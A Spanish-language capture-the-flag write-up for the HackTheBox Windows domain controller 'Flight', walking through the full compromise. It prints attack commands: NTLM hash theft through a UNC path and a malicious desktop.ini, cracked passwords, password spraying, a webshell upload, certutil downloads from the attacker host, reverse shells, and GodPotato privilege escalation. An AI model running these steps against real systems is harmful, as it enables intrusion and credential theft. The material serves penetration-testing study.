---
icon: windows
---

# Flight

### Resumen

#### Detalles

| Campo                 | Detalle     |
| --------------------- | ----------- |
| **Nombre**            | Flight      |
| **Sistema Operativo** | Windows     |
| **Plataforma**        | HackTheBox  |
| **Fecha**             | 10/12/2026  |
| **IP Objetivo**       | 10.129.1.44 |

#### Executive Summary

La máquina **Flight** es un Controlador de Dominio Windows de `flight.htb` que se comprometió por completo mediante una cadena de robo de hashes NTLM, reutilización de contraseñas y permisos de escritura sobre directorios web. El punto de entrada fue el vhost `school.flight.htb`, cuyo parámetro `view` permitía leer ficheros arbitrarios. Al apuntarlo a una ruta UNC del atacante, el servidor se autenticó por SMB y entregó el hash NTLMv2 de `svc_apache`, que se crackeó.

Con esas credenciales se enumeraron los usuarios del dominio y se comprobó que `S.Moon` reutilizaba la misma contraseña. `S.Moon` podía escribir en el recurso compartido `Shared`, donde un fichero `desktop.ini` malicioso provocó que `C.Bum` se autenticara contra el atacante, y su hash también se crackeó. `C.Bum` tenía permisos de escritura sobre el recurso `Web`, lo que permitió subir una webshell PHP, obtener una reverse shell como `svc_apache` y pasar a `C.Bum` con **RunasCs**.

Para la escalada, se identificó un sitio **IIS** interno en el puerto 8000 que servía el directorio `C:\inetpub\development`, escribible por `C.Bum`. Una reverse shell ASPX dio acceso como `iis apppool\defaultapppool`, cuenta con `SeImpersonatePrivilege`, que se abusó con **GodPotato** para obtener **NT AUTHORITY\SYSTEM**.

**Impacto:** compromiso total del Controlador de Dominio, incluyendo acceso como SYSTEM, debido a una lectura de ficheros que aceptaba rutas UNC, contraseñas débiles y reutilizadas, recursos compartidos con escritura sobre la raíz web y una cuenta de servicio IIS con privilegio de suplantación.

#### Técnicas

* Local File Inclusion (UNC path, file\_get\_contents)
* NTLM Hash Theft (Responder)
* Password Cracking (john)
* SMB Enumeration
* Password Spraying
* Credential Reuse
* NTLM Hash Theft (desktop.ini, ntlm\_theft)
* Writable Web Directory Abuse (SMB Web share, .phP)
* Lateral Movement (RunasCs)
* Writable Web Directory Abuse (internal IIS, aspx)
* SeImpersonatePrivilege Abuse (GodPotato)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering

```bash
sudo nmap -sS --min-rate 5000 -Pn -n -vv -p- 10.129.1.44 -oG allPorts
```

Detección de servicios y versiones de los puertos descubiertos

```bash
nmap -sCV -Pn -n -v -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49673,49674,49695 10.129.1.44 -oN fullScan
```

| Puerto     | Servicio | Versión                                                      |
| ---------- | -------- | ------------------------------------------------------------ |
| 53/tcp     | DNS      | Simple DNS Plus                                              |
| 80/tcp     | HTTP     | Apache httpd 2.4.52 ((Win64) OpenSSL/1.1.1m PHP/8.1.1)       |
| 88/tcp     | Kerberos | Microsoft Windows Kerberos                                   |
| 135/tcp    | RPC      | Microsoft Windows RPC                                        |
| 139/tcp    | NetBIOS  | Microsoft Windows netbios-ssn                                |
| 389/tcp    | LDAP     | Microsoft Windows Active Directory LDAP (Domain: flight.htb) |
| 445/tcp    | SMB      |                                                              |
| 464/tcp    | kpasswd5 |                                                              |
| 593/tcp    | RPC      | Microsoft Windows RPC over HTTP 1.0                          |
| 636/tcp    | LDAPS    |                                                              |
| 3268/tcp   | LDAP     | Microsoft Windows Active Directory LDAP (Domain: flight.htb) |
| 3269/tcp   | LDAPS    |                                                              |
| 5985/tcp   | WinRM    | Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)                      |
| 9389/tcp   | mc-nmf   | .NET Message Framing                                         |
| 49667+/tcp | msrpc    | Microsoft Windows RPC                                        |

El conjunto DNS + Kerberos + LDAP + SMB identifica la máquina como Controlador de Dominio de `flight.htb`. Además expone un servidor web **Apache** con **PHP**, poco habitual en un DC.

#### Enumeration

##### Web (flight.htb)

```bash
whatweb -a 3 http://10.129.1.44
```

```
http://10.129.1.44 [200 OK] Apache[2.4.52], HTTPServer[Apache/2.4.52 (Win64) OpenSSL/1.1.1m PHP/8.1.1], JQuery[1.4.2], PHP[8.1.1], Title[g0 Aviation]
```

Se empleó fuzzing de directorios y de archivos sin encontrar nada relevante (solo recursos estáticos y rutas con 403 como `phpmyadmin` o `server-status`).

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt -u http://flight.htb/FUZZ
ffuf -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-files-lowercase.txt -u http://flight.htb/FUZZ
```

Se pasó entonces a buscar virtual hosts, filtrando por el tamaño de la respuesta por defecto

```bash
ffuf -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt:FUZZ -u http://flight.htb -H "Host:FUZZ.flight.htb" -c -fs 7069
```

```
school                  Status: 200
```

**Resultado:** Se descubre el vhost `school.flight.htb`.

##### Web (school.flight.htb)

```bash
whatweb -a 3 http://school.flight.htb/
```

```
http://school.flight.htb/ [200 OK] Apache[2.4.52], PHP[8.1.1], Title[Aviation School], X-Powered-By[PHP/8.1.1]
```

* La navegación del sitio carga cada página a través del parámetro `view` de `index.php`

<figure><img src="../../../.gitbook/assets/Página principal de school.flight.htb.png" alt="Página principal de school.flight.htb"><figcaption><p>Navegación mediante el parámetro view de index.php</p></figcaption></figure>

* El parámetro `view` permitía leer ficheros locales con ruta absoluta, como `C:/Windows/win.ini`

<figure><img src="../../../.gitbook/assets/Lectura de win.ini mediante el parámetro view.png" alt="Lectura de win.ini mediante el parámetro view"><figcaption><p>Contenido de C:/Windows/win.ini incluido en la respuesta</p></figcaption></figure>

* Leyendo el propio `index.php` se obtuvo el código fuente. El parámetro se pasa a `file_get_contents()` y solo bloquea las cadenas `..`, `filter`, `\`, `htaccess` y `.shtml`

<figure><img src="../../../.gitbook/assets/Código fuente de index.php.png" alt="Código fuente de index.php"><figcaption><p>Lista negra del parámetro view y uso de file_get_contents</p></figcaption></figure>

**Webroot Path**: `C:/xampp/htdocs/school.flight.htb`

(Al usar `file_get_contents()` y no `include`, el contenido de los ficheros se devuelve como texto y el código PHP no se interpreta, por lo que se descartó obtener ejecución de comandos mediante RFI o Log Poisoning)

**Resultado:** Se identifica una **Local File Inclusion** de solo lectura. La lista negra bloquea `\` pero no `/`, por lo que acepta rutas UNC escritas con barras normales (`//IP/recurso`).

##### SMB / RPC

Se intentó la enumeración sin credenciales sin éxito: la sesión nula no permite listar usuarios, recursos ni RIDs, y la cuenta `Guest` está deshabilitada.

```bash
nxc smb 10.129.1.44
nxc smb 10.129.1.44 -u '' -p '' --shares
nxc smb 10.129.1.44 -u 'Guest' -p ''
rpcclient -N -U '%' 10.129.1.44
```

```
[*] Windows 10 / Server 2019 Build 17763 x64 (name:G0) (domain:flight.htb) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
STATUS_ACCESS_DENIED
STATUS_ACCOUNT_DISABLED
```

### Explotación

#### Foothold

* **Vulnerabilidades:** Local File Inclusion (rutas UNC) > NTLM Hash Theft + Password Spraying (Credential Reuse) + NTLM Hash Theft (`desktop.ini` en recurso compartido escribible) + Writable Web Directory (recurso `Web` sobre la raíz web)
* **Exploit:** `Responder`, `john`, `nxc`, `ntlm_theft`, `RunasCs`
* **Procedimiento:**

1. **NTLM Hash Theft mediante la LFI**: se apunta el parámetro `view` a un recurso SMB del atacante usando barras normales para evitar el filtro de `\`. El servidor intenta acceder a la ruta UNC y se autentica contra **Responder**, entregando el hash NTLMv2 de la cuenta que ejecuta Apache.

```http
GET /index.php?view=//10.10.14.60/ds/2 HTTP/1.1
Host: school.flight.htb
```

<figure><img src="../../../.gitbook/assets/Petición con ruta UNC en el parámetro view.png" alt="Petición con ruta UNC en el parámetro view"><figcaption><p>Petición a school.flight.htb con la ruta UNC del atacante</p></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Hash NTLMv2 de svc_apache capturado con Responder.png" alt="Hash NTLMv2 de svc_apache capturado con Responder"><figcaption><p>Hash NTLMv2 de flight\svc_apache recibido en Responder</p></figcaption></figure>

2. **Se crackea el hash obtenido con el diccionario `rockyou.txt`**

```bash
john NTLMv2_svc_apache.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
S@Ss!K@*t13      (svc_apache)
```

_Credenciales obtenidas:_ `svc_apache:S@Ss!K@*t13`

Se probaron las credenciales frente a WinRM sin éxito, ya que `svc_apache` no pertenece al grupo `Remote Management Users`.

3. **Enumeración autenticada de usuarios y política de contraseñas**: con `svc_apache` se listan los usuarios del dominio con su descripción y la política de contraseñas.

```bash
nxc smb 10.129.1.44 -u 'svc_apache' -p 'S@Ss!K@*t13' --users
```

<figure><img src="../../../.gitbook/assets/Usuarios del dominio con descripción.png" alt="Usuarios del dominio con descripción"><figcaption><p>Usuarios de flight.htb y sus descripciones</p></figcaption></figure>

```bash
nxc smb 10.129.1.44 -u 'svc_apache' -p 'S@Ss!K@*t13' --pass-pol
```

```
Minimum password length: 7
Password Complexity Flags: 000001
Account Lockout Threshold: None
```

Se obtuvo que no hay umbral de bloqueo de cuentas, por lo que se puede probar una contraseña contra todos los usuarios sin riesgo de bloquearlos. (Los recursos `Web`, `Users`, `Shared` y `NETLOGON` eran de solo lectura para `svc_apache` y no contenían nada relevante)

4. **Password Spraying**: se prueba la contraseña de `svc_apache` contra la lista de usuarios enumerados.

```bash
nxc smb 10.129.1.44 -u users.txt -p passwords.txt --continue-on-success
```

```
[+] flight.htb\S.Moon:S@Ss!K@*t13
```

_Credenciales obtenidas:_ `S.Moon:S@Ss!K@*t13`

`S.Moon` tampoco tenía acceso por WinRM, y se intentó AS-REP Roasting contra la lista de usuarios sin éxito.

5. **Se revisan los permisos de `S.Moon` sobre los recursos compartidos**

```bash
nxc smb 10.129.1.44 -u 'S.Moon' -p 'S@Ss!K@*t13' --shares
```

```
Shared          READ,WRITE
```

Se obtuvo permiso de escritura sobre `Shared`. Al subir ficheros se comprobó que hay un filtro por extensión: `.php` y `.zip` se rechazan, mientras que `.tar` e `.ini` se aceptan.

```bash
smbclient -U 'S.Moon%S@Ss!K@*t13' //10.129.1.44/Shared
```

```
smb: \> put shell.php
NT_STATUS_ACCESS_DENIED opening remote file \shell.php
smb: \> put test.txt test.ini
putting file test.txt as \test.ini (0,0 kB/s) (average 0,0 kB/s)
```

6. **NTLM Hash Theft mediante `desktop.ini`**: como `Shared` admite ficheros `.ini`, se genera un `desktop.ini` con `ntlm_theft` que define un icono alojado en un recurso SMB del atacante. Cuando un usuario abre la carpeta, el Explorador intenta cargar el icono y se autentica contra **Responder**.

**Reference**: https://hacktricks.wiki/en/windows-hardening/ntlm/places-to-steal-ntlm-creds.html

```bash
python3 ntlm_theft.py --server 10.10.14.60 -g desktopini -f desktop.ini
smbclient -U 'S.Moon%S@Ss!K@*t13' //10.129.1.63/Shared
```

```
smb: \> put desktop.ini
putting file desktop.ini as \desktop.ini (0,3 kB/s) (average 0,3 kB/s)
```

`desktop.ini`

```ini
[.ShellClassInfo]
IconResource=\\10.10.14.60\aa
```

<figure><img src="../../../.gitbook/assets/Hash NTLMv2 de c.bum capturado con Responder.png" alt="Hash NTLMv2 de c.bum capturado con Responder"><figcaption><p>Hash NTLMv2 de flight.htb\c.bum recibido en Responder</p></figcaption></figure>

7. **Se crackea el hash de `C.Bum` con el diccionario `rockyou.txt`**

```bash
john NTLMv2_c.bum.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
Tikkycoll_431012284 (c.bum)
```

_Credenciales obtenidas:_ `C.Bum:Tikkycoll_431012284`

Ningún otro usuario reutilizaba esta contraseña y `C.Bum` tampoco tenía acceso por WinRM.

8. **Webshell en el recurso `Web`**: `C.Bum` tiene permisos de escritura sobre `Web`, que contiene la raíz de `school.flight.htb`. Se suben webshells con varias extensiones que PHP suele interpretar y funciona `shell.phP`.

```bash
nxc smb 10.129.1.63 -u 'C.Bum' -p 'Tikkycoll_431012284' --shares
```

```
Web             READ,WRITE
```

```bash
smbclient -U 'C.Bum%Tikkycoll_431012284' //10.129.1.63/Web
```

```
smb: \> cd school.flight.htb
smb: \school.flight.htb\> put shell.php shell.phtml
smb: \school.flight.htb\> put shell.php shell.phP
```

<figure><img src="../../../.gitbook/assets/Ejecución de whoami desde la webshell.png" alt="Ejecución de whoami desde la webshell"><figcaption><p>La webshell se ejecuta como flight\svc_apache</p></figcaption></figure>

9. **Reverse shell como `svc_apache`**: desde la webshell se lanza una reverse shell de PowerShell hacia el puerto 9401.

<figure><img src="../../../.gitbook/assets/Reverse shell como svc_apache.png" alt="Reverse shell como svc_apache"><figcaption><p>Conexión recibida como flight\svc_apache en C:\xampp\htdocs\school.flight.htb</p></figcaption></figure>

10. **Lateral Movement con RunasCs**: como `C.Bum` no puede conectarse por WinRM, se usa `Invoke-RunasCs` desde la shell de `svc_apache` para lanzar una PowerShell con sus credenciales y redirigirla al atacante.

```powershell
certutil -f -urlcache http://10.10.14.60:8000/Invoke-RunasCs.ps1 Invoke-RunasCs.ps1
Import-Module .\Invoke-RunasCs.ps1 -Force
Invoke-RunasCs -U C.Bum -Password Tikkycoll_431012284 -Command "powershell.exe" -Remote 10.10.14.60:9402
```

<figure><img src="../../../.gitbook/assets/Reverse shell como c.bum.png" alt="Reverse shell como c.bum"><figcaption><p>Shell recibida como flight\c.bum</p></figcaption></figure>

* **Evidencia:** (`user.txt`)

<figure><img src="../../../.gitbook/assets/Descarga de user.txt por SMB.png" alt="Descarga de user.txt por SMB"><figcaption><p>user.txt en el escritorio de C.Bum, descargado desde el recurso Users</p></figcaption></figure>

<figure><img src="../../../.gitbook/assets/Contenido de user.txt (1).png" alt="Contenido de user.txt"><figcaption><p>Flag de usuario</p></figcaption></figure>

#### Privesc

Una vez se obtiene la shell como `C.Bum`, sus privilegios no ofrecen ninguna vía directa de escalada.

```powershell
whoami /priv
```

```
SeMachineAccountPrivilege     Add workstations to domain     Disabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

* **Vulnerabilidades:** Writable Web Directory (`C:\inetpub\development` servido por un IIS interno) + SeImpersonatePrivilege Abuse
* **Exploit:** reverse shell ASPX (https://gist.github.com/qtc-de/19dfc9018685fce1ba2092c8e2382a79), `GodPotato`
* **Procedimiento:**

1. **Descubrimiento de un servicio interno**: con `netstat` se observa el puerto 8000 en escucha, que no aparecía en el escaneo externo. El proceso propietario es el PID 4 (`System`), que corresponde a `HTTP.sys`, el driver que usa **IIS** para servir sitios. Junto al directorio `C:\inetpub`, indica que hay un sitio IIS accesible solo desde la propia máquina.

```
TCP    [::]:8000              [::]:0                 LISTENING       4
```

2. **Reverse shell ASPX en el sitio interno**: `C.Bum` puede escribir en `C:\inetpub\development`, que es el directorio que sirve el sitio del puerto 8000. Se sube una reverse shell ASPX y se solicita desde la propia máquina.

```powershell
cd C:\inetpub\development
certutil -f -urlcache http://10.10.14.60:8000/reverse.aspx reverse.aspx
curl http://127.0.0.1:8000/reverse.aspx
```

<figure><img src="../../../.gitbook/assets/Reverse shell como iis apppool-defaultapppool.png" alt="Reverse shell como iis apppool\defaultapppool"><figcaption><p>Shell recibida como iis apppool\defaultapppool</p></figcaption></figure>

Se obtuvo acceso como la identidad del pool de aplicaciones de IIS: `iis apppool\defaultapppool`

3. **Se revisan los privilegios de la cuenta de IIS**

```bat
whoami /priv
```

```
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
```

Las cuentas de servicio de IIS tienen `SeImpersonatePrivilege`, que permite suplantar el token de SYSTEM mediante un ataque de la familia **Potato**.

4. **SeImpersonatePrivilege Abuse con GodPotato**

```bat
cd C:\Users\Public
certutil -f -urlcache http://10.10.14.60:8000/GodPotato-NET4.exe GodPotato.exe
GodPotato.exe -cmd "whoami"
```

```
nt authority\system
```

Se lanza con GodPotato una reverse shell de PowerShell codificada en base64 hacia el puerto 9404.

```bat
GodPotato.exe -cmd "powershell -e <payload base64>"
```

* **Evidencia:** (`root.txt`)

<figure><img src="../../../.gitbook/assets/Shell como SYSTEM y root.txt.png" alt="Shell como SYSTEM y root.txt"><figcaption><p>Shell como nt authority\system y lectura de root.txt</p></figcaption></figure>

#### Notes

* Hay que añadir `flight.htb` y `school.flight.htb` al `/etc/hosts`.
* La máquina se reinició dos veces durante la resolución: `10.129.1.44`, luego `10.129.1.63` y por último `10.129.1.103`.
* Responder en modo análisis (`-A`) no envenena peticiones, pero su servidor SMB sigue capturando los hashes de quien se conecte, que es lo que se necesita aquí.
* El sitio IIS del puerto 8000 solo es accesible desde la máquina, por eso la petición a `reverse.aspx` se hace contra `127.0.0.1`.
